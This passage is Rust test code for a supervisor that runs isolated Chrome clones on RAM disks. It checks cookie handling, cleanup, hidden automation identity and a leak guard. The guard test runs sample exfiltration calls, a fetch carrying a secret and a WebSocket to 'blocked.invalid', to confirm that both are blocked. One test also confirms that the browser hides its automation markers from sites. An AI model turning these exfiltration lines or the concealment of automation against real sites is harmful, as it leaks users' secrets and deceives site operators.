                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                }
            });
            port
        }

        fn command_line(pid: u32) -> String {
            let output = Command::new("ps")
                .args(["-p", &pid.to_string(), "-ww", "-o", "command="])
                .output()
                .unwrap();
            String::from_utf8_lossy(&output.stdout).into_owned()
        }

        fn cookie_db_bytes(dir: &Path, found: &mut Vec<u8>) {
            let Ok(entries) = fs::read_dir(dir) else { return };
            for entry in entries.flatten() {
                let path = entry.path();
                if path.is_dir() {
                    cookie_db_bytes(&path, found);
                } else if path
                    .file_name()
                    .and_then(|name| name.to_str())
                    .is_some_and(|name| name == "Cookies" || name == "Cookies-journal")
                {
                    found.extend(fs::read(&path).unwrap_or_default());
                }
            }
        }

        #[test]
        fn a_headed_clone_keeps_normal_browser_identity_after_navigation() {
            let Some(browser) = live_browser() else { return };
            let dir = tempfile::tempdir().unwrap();
            let supervisor = CloneSupervisor::with_parts(
                dir.path().join("ledger.json"), dir.path().join("mounts"), Box::new(RamDisk),
                CloneConfig { browser: Some(browser), guarded: true, ..CloneConfig::default() },
            );
            let info = supervisor.spawn_clone().expect("headed Chrome starts");
            eprintln!("headed live clone: {}", info.product);
            let command = command_line(info.pid);
            assert!(command.contains("--remote-debugging-pipe"), "{command}");
            for flag in ["--enable-automation", "--test-type", "--headless", "--remote-debugging-port"] {
                assert!(!command.contains(flag), "{command}");
            }
            let identity = || {
                let reply = supervisor.page_call(&info.id, "Runtime.evaluate", json!({
                    "expression": "({webdriver:navigator.webdriver,ua:navigator.userAgent})",
                    "returnByValue": true,
                })).unwrap();
                let value = &reply["result"]["value"];
                assert_eq!(value["webdriver"], false, "{value}");
                assert!(!value["ua"].as_str().unwrap().contains("HeadlessChrome"), "{value}");
            };
            identity();
            supervisor.clone_guard(&info.id).unwrap().lock().unwrap().allow_host("localhost");
            let port = serve_blank_page();
            let reply = supervisor.page_call(&info.id, "Page.navigate", json!({"url": format!("http://localhost:{port}")})).unwrap();
            assert!(reply.get("errorText").is_none(), "{reply}");
            assert!(wait_until(5000, || {
                supervisor.page_call(&info.id, "Runtime.evaluate", json!({
                    "expression": "document.body?.innerText === 'ok'", "returnByValue": true,
                })).ok().is_some_and(|reply| reply["result"]["value"] == true)
            }), "the guarded page did not load");
            identity();
            supervisor.destroy(&info.id).unwrap();
            assert!(!info.mount.exists());
            assert!(!pid_alive(info.pid));
        }

        #[test]
        fn a_real_clone_keeps_session_cookies_in_memory_and_ejects_its_ram_disk() {
            let Some(browser) = live_browser() else { return };
            let dir = tempfile::tempdir().unwrap();
            let supervisor = CloneSupervisor::with_parts(
                dir.path().join("browser-clones.json"),
                dir.path().join("mounts"),
                Box::new(RamDisk),
                CloneConfig {
                    browser: Some(browser),
                    headless: true,
                    ..CloneConfig::default()
                },
            );

            let info = supervisor.spawn_clone().expect("the clone starts");
            eprintln!("live clone: {} pid={} mount={}", info.product, info.pid, info.mount.display());
            assert!(is_mount_point(&info.mount), "the profile is not on its own volume");
            let canonical = fs::canonicalize(&info.mount).unwrap();
            let mounts = Command::new("/sbin/mount").output().unwrap();
            let mounts = String::from_utf8_lossy(&mounts.stdout);
            let line = mounts
                .lines()
                .find(|line| line.contains(&format!(" on {} (", canonical.display())))
                .unwrap_or_else(|| panic!("{} is not in the mount table", canonical.display()));
            for option in ["nobrowse", "nosuid", "nodev"] {
                assert!(line.contains(option), "{option} missing: {line}");
            }
            assert!(
                !mounts.lines().any(|line| line.contains(&format!(" on /Volumes/{VOLUME_LABEL}"))),
                "a clone volume is visible under /Volumes"
            );
            let command = command_line(info.pid);
            assert!(command.contains("--remote-debugging-pipe"), "{command}");
            assert!(!command.contains("--remote-debugging-port"), "{command}");
            assert!(
                command.contains(&format!("--user-data-dir={}", info.mount.display())),
                "{command}"
            );

            let suffix = &Uuid::new_v4().simple().to_string()[..8];
            let session_name = format!("bridge_clone_session_{suffix}");
            let session_value = format!("session-secret-{suffix}");
            let control_name = format!("bridge_clone_control_{suffix}");
            let session = CookieSpec {
                name: session_name.clone(),
                value: session_value.clone(),
                domain: "localhost".into(),
                path: "/".into(),
                secure: false,
                http_only: false,
                same_site: Some(SameSite::Lax),
            };
            supervisor
                .load_session(&info.id, vec![session])
                .expect("session cookies load and read back as session");
            let expires = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_secs_f64()
                + 31_536_000.0;
            supervisor
                .cdp(
                    &info.id,
                    None,
                    "Storage.setCookies",
                    json!({ "cookies": [{
                        "name": control_name, "value": "control", "domain": "localhost",
                        "path": "/", "expires": expires,
                    }] }),
                )
                .expect("the control cookie is stored");

            let port = serve_blank_page();
            let target = supervisor
                .cdp(&info.id, None, "Target.createTarget", json!({ "url": "about:blank" }))
                .unwrap();
            let attached = supervisor
                .cdp(
                    &info.id,
                    None,
                    "Target.attachToTarget",
                    json!({ "targetId": target["targetId"], "flatten": true }),
                )
                .unwrap();
            let session_id = attached["sessionId"].as_str().unwrap().to_owned();
            supervisor
                .cdp(
                    &info.id,
                    Some(&session_id),
                    "Page.navigate",
                    json!({ "url": format!("http://localhost:{port}/") }),
                )
                .unwrap();
            let mut in_page = String::new();
            let read = wait_until(10_000, || {
                in_page = supervisor
                    .cdp(
                        &info.id,
                        Some(&session_id),
                        "Runtime.evaluate",
                        json!({ "expression": "document.cookie", "returnByValue": true }),
                    )
                    .ok()
                    .and_then(|reply| reply["result"]["value"].as_str().map(str::to_owned))
                    .unwrap_or_default();
                in_page.contains(&format!("{session_name}={session_value}"))
            });
            assert!(read, "document.cookie was {in_page:?}");

            let profile = supervisor.profile_dir(&info.id).unwrap();
            let on_disk_now = |needle: &str| {
                let mut bytes = Vec::new();
                cookie_db_bytes(&profile, &mut bytes);
                bytes
                    .windows(needle.len())
                    .any(|window| window == needle.as_bytes())
            };
            assert!(
                !on_disk_now(&session_value),
                "the session cookie's value is on disk while the clone is running"
            );

            supervisor.destroy(&info.id).unwrap();
            assert!(!info.mount.exists(), "the RAM disk mount survived destroy");
            assert!(
                supervisor.profile_dir(&info.id).is_none(),
                "the clone's profile survived destroy"
            );
            let processes = Command::new(PS).args(["-ax", "-ww", "-o", "command="]).output().unwrap();
            let survivors: Vec<String> = String::from_utf8_lossy(&processes.stdout)
                .lines()
                .filter(|line| line.contains(&info.mount.to_string_lossy().into_owned()))
                .map(str::to_owned)
                .collect();
            assert!(survivors.is_empty(), "processes outlived destroy: {survivors:?}");
            let _ = control_name;
            let devices = Command::new(HDIUTIL).arg("info").output().unwrap();
            assert!(
                !String::from_utf8_lossy(&devices.stdout).contains(&info.id),
                "hdiutil still lists the volume"
            );
        }

        fn serve_recording_page() -> (u16, Arc<Mutex<Vec<String>>>) {
            let listener = TcpListener::bind("127.0.0.1:0").unwrap();
            let port = listener.local_addr().unwrap().port();
            let log: Arc<Mutex<Vec<String>>> = Arc::default();
            let sink = Arc::clone(&log);
            thread::spawn(move || {
                for stream in listener.incoming() {
                    let Ok(mut stream) = stream else { break };
                    let mut buffer = [0u8; 2048];
                    let read = stream.read(&mut buffer).unwrap_or(0);
                    let request = String::from_utf8_lossy(&buffer[..read]);
                    if let Some(path) = request.lines().next().and_then(|l| l.split(' ').nth(1)) {
                        lock(&sink).push(path.to_owned());
                    }
                    let body = "<html><body>ok</body></html>";
                    let _ = write!(
                        stream,
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                }
            });
            (port, log)
        }

        #[test]
        fn the_leak_guard_blocks_exfiltration_but_allows_the_task() {
            let Some(browser) = live_browser() else { return };
            let dir = tempfile::tempdir().unwrap();
            let supervisor = CloneSupervisor::with_parts(
                dir.path().join("browser-clones.json"),
                dir.path().join("mounts"),
                Box::new(RamDisk),
                CloneConfig {
                    browser: Some(browser),
                    headless: true,
                    guarded: true,
                    ..CloneConfig::default()
                },
            );
            let info = supervisor.spawn_clone().expect("the guarded clone starts");
            let (port, log) = serve_recording_page();

            let secret = "LEAKME_secret_1234567890";
            {
                let guard = supervisor.clone_guard(&info.id).expect("guarded");
                let mut guard = guard.lock().unwrap();
                guard.allow_host("127.0.0.1");
                guard.add_secret("owner.example", secret);
            }

            let target = supervisor
                .cdp(&info.id, None, "Target.createTarget", json!({ "url": "about:blank" }))
                .unwrap();
            let attached = supervisor
                .cdp(
                    &info.id,
                    None,
                    "Target.attachToTarget",
                    json!({ "targetId": target["targetId"], "flatten": true }),
                )
                .unwrap();
            let sid = attached["sessionId"].as_str().unwrap().to_owned();

            supervisor
                .cdp(&info.id, Some(&sid), "Page.navigate", json!({ "url": format!("http://127.0.0.1:{port}/") }))
                .unwrap();
            assert!(
                wait_until(10_000, || lock(&log).iter().any(|p| p == "/")),
                "the allowed page never loaded through the proxy"
            );

            let _ = supervisor.cdp(
                &info.id,
                Some(&sid),
                "Runtime.evaluate",
                json!({ "expression": format!(
                    "fetch('/collect?c={secret}').catch(()=>{{}})"
                ) }),
            );
            let _ = supervisor.cdp(
                &info.id,
                Some(&sid),
                "Runtime.evaluate",
                json!({ "expression":
                    "try{new WebSocket('ws://blocked.invalid/leak')}catch(e){}"
                }),
            );

            let guard = supervisor.clone_guard(&info.id).unwrap();
            let blocked_l1 = wait_until(8000, || {
                guard.lock().unwrap().blocked().iter().any(|b| b.layer == "request-checker")
            });
            let blocked_l2 = wait_until(8000, || {
                guard
                    .lock()
                    .unwrap()
                    .blocked()
                    .iter()
                    .any(|b| b.layer == "egress-proxy" && b.host == "blocked.invalid")
            });
            assert!(blocked_l1, "layer 1 did not block the secret-bearing request");
            assert!(blocked_l2, "layer 2 did not block the WebSocket");
            assert!(
                !lock(&log).iter().any(|p| p.starts_with("/collect")),
                "the leak reached the collector: {:?}",
                lock(&log)
            );
            assert!(
                guard.lock().unwrap().blocked().iter().all(|b| !b.reason.contains(secret)),
                "a block record leaked the secret value"
            );

            supervisor.destroy(&info.id).unwrap();
        }
    }
}
